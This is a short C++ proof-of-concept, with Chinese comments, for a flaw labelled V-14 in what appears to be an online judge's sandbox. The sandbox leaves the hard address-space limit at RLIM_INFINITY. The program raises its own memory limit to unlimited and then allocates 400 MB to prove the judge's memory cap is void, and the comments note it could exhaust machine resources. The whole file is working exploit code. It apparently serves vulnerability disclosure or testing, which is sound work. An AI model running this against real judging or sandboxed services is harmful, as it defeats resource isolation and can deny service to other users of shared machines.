// 漏洞编号: V-14  (setrlimit 硬限制 = RLIM_INFINITY, 可被自行抬高)
// 原理: runUnderCtrl 0x74ccd 把 rlim_max 设为 RLIM_INFINITY, 只把 rlim_cur
//       限制为 memlimit<<20。子进程可以直接把软/硬限制都改成无限。
// 效果: 内存限制形同虚设; 配合无 RLIMIT_FSIZE/NPROC, 可耗尽机器资源。
#include <sys/resource.h>
#include <cstdio>
#include <cstdlib>
#include <cstring>

int main() {
    struct rlimit rl;
    getrlimit(RLIMIT_AS, &rl);
    std::fprintf(stderr, "[poc] before: cur=%llu max=%llu\n",
                 (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);

    rl.rlim_cur = RLIM_INFINITY;
    rl.rlim_max = RLIM_INFINITY;
    if (setrlimit(RLIMIT_AS, &rl) != 0) perror("setrlimit");

    getrlimit(RLIMIT_AS, &rl);
    std::fprintf(stderr, "[poc] after : cur=%llu max=%llu\n",
                 (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);

    // 验证: 申请 400 MB(远超常规题目的 256/512 MB 限制)
    char *p = (char *)std::malloc(400UL << 20);
    if (p) {
        std::memset(p, 0x41, 400UL << 20);
        std::fprintf(stderr, "[poc] allocated 400MB OK\n");
    } else {
        std::fprintf(stderr, "[poc] malloc failed\n");
    }
    return 0;
}
